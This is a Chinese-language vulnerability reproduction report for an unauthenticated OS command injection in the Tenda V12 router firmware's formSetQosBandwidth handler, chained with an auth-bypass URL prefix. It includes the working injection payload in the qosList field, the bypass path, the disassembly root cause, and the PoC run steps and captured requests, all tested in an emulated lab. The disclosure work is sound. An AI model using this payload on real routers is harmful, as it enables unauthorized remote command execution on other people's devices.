# VULN-v12-cmdi2-formsetqosbandwidth —— Tenda V12 V56.1.1.11 `/boaform/formSetQosBandwidth` `qosList` 参数 OS 命令注入（未授权可达）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Tenda V12，固件 V56.1.1.11（`US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`；MIPS32 大端 /
  uClibc 0.9.33；镜像 digest `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`）
- 发现来源：本轮用户要求深挖超危/高危漏洞（命令注入线）；本任务不是单 CVE 种子流程，未做 NVD 扩展。
- 漏洞组件：厂商 `libmib.so` / `boa`（均**未改动**）的 `formSetQosBandwidth`（boa `0x47a8f0`，
  URL `/boaform/formSetQosBandwidth`）→ `qos_ip_range_operate`（libmib `0x51b50`）
- 触发：`POST /boaform/adminX/boaform/admin/formSetQosBandwidth`（未授权，使用
  `REPORT-VULN-v12-misc-authbypass.md` 的 `auth_authorize` 前缀边界缺陷），
  `enblQos=1` 且 `qosList=d, 1,\necho <mark>>web/qs 11,...`
- 可观察现象（对照 → 触发）：
  - 对照：未授权 `POST /boaform/formSetQosBandwidth`（普通路径，同 payload）→ `302` 到
    `/admin/login.asp`，handler 未执行，随后 `GET /qs` 不含本次 mark
  - 触发：未授权 `POST /boaform/adminX/boaform/admin/formSetQosBandwidth`（同 payload）→ `200`
    `{ "errCode": 0 }`，随后登录后 `GET /qs` → `200`，body 含本次 mark
- 证据（本目录）：
  - `evidence/VULN-v12-cmdi2-formsetqosbandwidth.pcap` —— 144 帧真实抓包（19,648 字节，sha256 见
    `evidence/SHA256SUMS`）
  - `poc/vuln-v12-cmdi2-formsetqosbandwidth.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告 —— 静态反汇编、记录布局、pcap 逐流摘要、边界

## 2. 前置条件与边界

- 需要：能访问设备管理口 TCP 80（Boa 的 `/boaform/` 接口）。
- **不需要**管理员会话：普通路径 `/boaform/formSetQosBandwidth` 未登录被 Boa 302 到
  `/admin/login.asp`（对照）；走 `/boaform/adminX/boaform/admin/formSetQosBandwidth` 时重新到达同一
  handler 且不要求会话（`auth_authorize` 前缀边界缺陷 + `handleForm()` 的 `strstr(path, "/boaform/admin/")`，
  详见 `REPORT-VULN-v12-misc-authbypass.md`）。
- 需要 `enblQos` 非空（进入添加分支）；`qosList` 需按 6 字段格式给出（逗号/分号分隔），
  且第 2 字段经 `atoi()` 必须非 0（见 §5.1 的记录布局，PoC 用 " 1" 同时作为注入字符串的一部分）。
- 证据强度边界（如实）：
  - 本报告证明的是**注入的 shell 命令确实执行**：`qosList` 第 3 字段内的换行符把 `system()`
    执行的 `sh /etc/ip_range.sh ...` 命令行切成两行，第二行 `echo <mark>>web/qs ...` 写进
    webroot，并用 `GET /qs` 读回。**不是**命令输出回显。
  - 未做：反弹 shell / 持久化 / 提权；未验证 `tc` / 厂商脚本里防火墙规则真的被 `ip_range.sh` 加上
    （本环境无对应网络栈；注入点在 `snprintf` 拼命令行本身）。
  - 第一条 shell 行（`sh /etc/ip_range.sh <id> add `）会正常执行到脚本中；`ip_range.sh` 是厂商
    固件自带的脚本（rootfs `/etc/ip_range.sh`，见 §5.1）。本环境中该行不产生可观察副作用，不影响
    第二行的注入命令。
- 未覆盖路径：
  - `qosList` 中 `del`/`active` 等其它分支未单独构造注入（本 handler 至少 `add` 分支已验证）。
  - 其他 QoS handler（`formQosPolicy`/`formQosRule`/`formQosRuleEdit` 等）不在本报告范围，未逐个复现。

## 3. 复现环境

- 镜像 digest：`docker image inspect --format '{{.Id}}'` →
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`
  （镜像名按脱敏约定不写前缀，`docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56.1.1.11$'`
  自发现）。
- 启动：`docker run -itdP --name <name> <image>`（`-P` 随机宿主端口，
  `docker port <name> 80/tcp` 现查；无额外权限）。就绪约 1–2 秒。
- 与真实设备的差异（仿真垫片；厂商 `boa`/`libmib.so` 原样未改，详见仓库 README）：
  1. 厂商 MIPS32 二进制经 `qemu-mips-static` + `chroot /v12root` 运行。
  2. `/bin/configd` 打了 `mib_init()` 强制成功的补丁；MIB 播种默认凭据 `admin`/`admin`。
     （本漏洞只依赖 MIB 记录写入，不依赖默认凭据。）
  3. Boa 的 cwd 是 `/home/httpd`（chroot 内 `/home/httpd`），DocumentRoot `web`；注入的
     `echo ... > web/qs` 落在 webroot，可用 `GET /qs` 读回。这是 PoC 的证据回读通道。
  4. 本环境无 `tc` 可用（qemu 用户态仿真），`ip_range.sh` 内部 `tc` 命令可能失败；与注入
     本身无关。
- 默认凭据：`/etc/config_default.xml` 的 `SUSER_NAME=admin`、`SUSER_PASSWORD=admin`
  （已由镜像 entry 写入 MIB）。

## 4. 复现步骤（可重跑）

```bash
# 0) 起环境
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56\.1\.1\.11$' | head -1)
docker run -itdP --name v12b "$IMG"
PORT=$(docker port v12b 80/tcp | sed 's/.*://')
#    等 /admin/login.asp 200（约 1–2 秒）

# 1) 抓包（macOS 手工流程；状态在 ~/.cache/vuln-repro-capture/<ID>）
bash $KIT/scripts/capture-pcap.sh start VULN-v12-cmdi2-formsetqosbandwidth --port $PORT --iface lo0 --max-secs 10
#    记下 STARTED 行的 nonce（本报告为 RV-8408e792b82b2a092f3c87f2）

# 2) 跑 PoC（REPRO_NONCE 带进每个请求的 X-Repro-Nonce 头）
REPRO_NONCE=<nonce> python3 poc/vuln-v12-cmdi2-formsetqosbandwidth.py --target "http://127.0.0.1:$PORT"
#    → 9 项 check 全 PASS，末行 REPRO_VERDICT: PASS ...

# 3) 停包并归档
bash $KIT/scripts/capture-pcap.sh stop VULN-v12-cmdi2-formsetqosbandwidth --summary
bash $KIT/scripts/capture-pcap.sh archive VULN-v12-cmdi2-formsetqosbandwidth \
     evidence/VULN-v12-cmdi2-formsetqosbandwidth.pcap   # 与其它写者串行化（withlock）
bash $KIT/scripts/capture-pcap.sh discard VULN-v12-cmdi2-formsetqosbandwidth

# 4) 动态验证 + 写回 MANIFEST（withlock 包住）
python3 coordination/withlock.py bash $KIT/scripts/repro-verify.sh \
     poc/vuln-v12-cmdi2-formsetqosbandwidth.py --target "http://127.0.0.1:$PORT" \
     --cve VULN-v12-cmdi2-formsetqosbandwidth --nonce <nonce> --update-manifest
#    → REPRO_VERIFY: PASS
```

## 5. 判定依据（证据）

### 5.1 静态根因

厂商 `boa`（未改动，sha256 `eb3b4547033954804b68d4f980ed9a59e52a52d2042e055bdc6df629f6eda3ac`）：

`formSetQosBandwidth`（`0x47a8f0`）读 `qosList`（`boaGetVar`）并用 `strtok(qosList, ",;")` 切成
6 个字段，`strncpy` 写进一个 0x4b 字节的 MIB 记录（类型 `0x1af`）：

```
token1 -> rec+0x04 (33B)  desc
token2 -> rec+0x39 ( 2B)  enable   # atoi(rec+0x39) 必须 != 0
token3 -> rec+0x25 (16B)  startIp
token4 -> rec+0x35 ( 4B)  endIp
token5 -> rec+0x3b ( 8B)  upstream
token6 -> rec+0x43 ( 8B)  downstream
```

随后调用 `qos_ip_range_operate("add")`（libmib `0x51b50`），该函数把记录字段拼进 shell 命令行：

```
snprintf(buf, 0x7d,
         "sh %s %d %s %s %s %s %s %d %d",
         "/etc/ip_range.sh", rec_id, "add",
         rec+0x25, rec+0x35, rec+0x3b, rec+0x43, n1, n2)   ; 0x51e9c
system(buf)                                                ; 0x51eb8
```

注入机理：`strncpy` 按槽位长度拷贝，**填满槽位时没有 NUL 终止符**，因此各 `rec+0xNN` 处的
C 字符串会顺延到后续槽位。PoC 构造的 23 字节串 `S1 = "\necho <mark7>>web/qs 11"`（长度 23）
被切成 token3(16B)+token4(4B)+token2(2B)+token5(1B)：

- `rec+0x25` 字符串 = 23 字节 `S1`（含开头的 `\n`，`strtok` 分隔符只有 `,;`，换行保留）
- `rec+0x35` 字符串 = `b/qs 11`
- `rec+0x3b` 字符串 = `1`，`rec+0x43` = `0`
- `atoi(rec+0x39)` 读到 `" 1"` = 1 → 通过门限

于是 `system()` 实际收到的命令行（以 `qosList='d, 1,\necho 4f616ff>we,b/qs,1,0'` 为例）：

```
sh /etc/ip_range.sh <id> add
echo 4f616ff>web/qs 11 1 b/qs 11 1 0 1 1
```

第二行由 `/bin/sh` 执行，`echo ... > web/qs` 把 mark 写入 Boa cwd 的 webroot 文件 `web/qs`。
厂商固件自带 `/etc/ip_range.sh`（rootfs 内，`#!/bin/sh`，参数 `ID ACTION IPSTART IPEND MUPLOAD
MDOWNLOAD UPLOAD DOWNLOAD`）——注入不是靠它不存在，而是靠 `system()` 对拼好的命令行再次交给 shell。

### 5.2 PCAP

- 文件：`evidence/VULN-v12-cmdi2-formsetqosbandwidth.pcap`
- 帧数：144，字节数：19,648
- sha256：`87509d61b483b1e26ea3349ef644aad8bc884c06c8ee25493493328a6debe8f8`
- 本次运行 nonce：`RV-8408e792b82b2a092f3c87f2`（MANIFEST 的 `nonce` 字段；pcap 原始字节中出现
  12 次——来自每个请求的 `X-Repro-Nonce` 头，证明抓包来自本次 PoC 运行）
- 会话摘要（`tshark -q -z conv,tcp`：12 条 TCP 会话，各 12 帧；全为 127.0.0.1:56826）
- HTTP 请求/响应序列（`tshark -Y http.request/http.response`）：

| 帧 | 请求 | 响应码 | 说明 |
|---|---|---|---|
| 5 | POST `/boaform/admin/formLogout` | 302（frame 9） | 起始登出 |
| 17 | GET `/easySet.html` | 302（frame 21） | setup：未授权态确认 |
| 29 | POST `/boaform/formSetQosBandwidth` | 302（frame 33） | **对照**：普通路径被拦到 login，handler 不执行 |
| 41 | POST `/boaform/admin/formLogin` | 301（frame 45） | 登录 admin/admin |
| 53 | GET `/qs` | 200（frame 55） | pre-trigger：不含本次 mark |
| 65 | POST `/boaform/admin/formLogout` | 302（frame 69） | 恢复未授权态 |
| 89 | POST `/boaform/adminX/boaform/admin/formSetQosBandwidth` | 200（frame 93） | **触发**：未授权、handler 执行，`{ "errCode": 0 }` |
| 101 | POST `/boaform/admin/formLogin` | 301（frame 105） | 回读凭据 |
| 113 | GET `/qs` | 200（frame 115） | **证据**：body 含本次 mark |
| 125 | POST `/boaform/admin/formLogout` | 302（frame 129） | cleanup |
| 137 | GET `/easySet.html` | 302（frame 141） | cleanup 确认 |

（帧号/响应码为 tshark 逐字段读数；请求路径与 §4 的 PoC 顺序一致。）

### 5.3 关键响应

- 触发响应（frame 93）：`HTTP/1.0 200 OK`，body `{ "errCode": 0 }`（handler 执行成功）。
- 证据响应（frame 115）：`GET /qs` → `HTTP/1.0 200 OK`，body 为
  `d14be66 11 b/qs 11 1 0 1 1 `（`repro-verify.sh` 最近一次重跑轮的 mark，与 MANIFEST `evidence` 一致；pcap 抓包轮的请求体中可见
  `qosList=d%2C%201%2C%0Aecho%205bcae36%3Ewe%2Cb%2Fqs%2C1%2C0`，即 mark 5bcae36 的那一轮）。
  body 内容 = `echo` 的全部参数去掉重定向目标后的文本，正是注入拼接的结果。
- 触发请求体（pcap 原始字节，frame 89）：
  `enblQos=1&qosList=d%2C%201%2C%0Aecho%205bcae36%3Ewe%2Cb%2Fqs%2C1%2C0`
  解码：`enblQos=1&qosList=d, 1,\necho 5bcae36>we,b/qs,1,0`

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| setup | 登出后 `GET /easySet.html` | 302 → login | 302 `/admin/login.asp` |
| 对照（普通路径） | 未授权 `POST /boaform/formSetQosBandwidth`，同 payload | 302 → login，handler 不执行 | 302 `/admin/login.asp`；`GET /qs` 无本次 mark |
| 登录 | `POST /boaform/admin/formLogin` admin/admin | 301 → easySet.html | 301 `/easySet.html` |
| pre-trigger | `GET /qs` | 不含本次 mark | 200，仅含上一轮 mark，不含本轮 mark |
| logout | `POST /boaform/admin/formLogout` | 302 | 302 `/admin/login.asp` |
| **触发** | 未授权 `POST /boaform/adminX/boaform/admin/formSetQosBandwidth`，`enblQos=1` + 注入 `qosList` | handler 执行（200 errCode 0），`system()` 行 2 落盘 | 200 `{ "errCode": 0 }`；随后 `GET /qs` 200 含本轮 mark |
| 证据 | 重新登录后 `GET /qs` | 200 且 body 含本轮 mark | 200，body 含 mark |
| cleanup | 登出后 `GET /easySet.html` | 302 | 302 |

判定标准：**对照**（普通路径）被拦且不产生副作用，**触发**（前缀边界路径）在**无会话**状态下
让 handler 执行，且 `qos_ip_range_operate` 的 `system()` 拼接命令行中的换行确实让注入行执行并
写进 webroot → PASS。`repro-verify.sh` 复核结论：`REPRO_VERIFY: PASS`（9/9 checks，退出码 0）。

## 7. 没测 / 未成功的部分（如实边界）

- 未做 RCE 之后的提权/持久化/反弹连接；证据仅为「注入命令写 webroot 文件并从 HTTP 读回」。
- 未验证注入后厂商脚本实际下发的网络规则效果（仿真环境无内核网络栈），也不声称对
  `ip_range.sh` 的其它参数位（token5/token6 数值）有影响。
- 未测真实硬件固件：仅实验镜像（qemu-mips-static + chroot）；与真机差异见 §3。
- 未授权可达这一前置来自另一个独立缺陷（`auth_authorize` 前缀边界绕过，见
  `REPORT-VULN-v12-misc-authbypass.md`）；修复该绕过后，同一注入仍需管理员会话。
- `/boaform/adminX/boaform/admin/<handler>` 之外的绕过形态未逐一枚举。
- pcap 未逐帧贴 hexdump（原件随交付，可 tshark 复核）。

## 8. 参考

- 同目录 `REPORT-VULN-v12-misc-authbypass.md`（未授权可达前置：`auth_authorize` `0x42122c`，
  `handleForm` `strstr(path, "/boaform/admin/")` `0x42343c`）
- 同目录 `REPORT-CVE-2026-155218.md`（同一环境种子：`system('/bin/sh /tmp/omcishell')` 命令注入）
- 厂商固件：`US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`；`boa` sha256
  `eb3b4547033954804b68d4f980ed9a59e52a52d2042e055bdc6df629f6eda3ac`；rootfs `/etc/ip_range.sh`
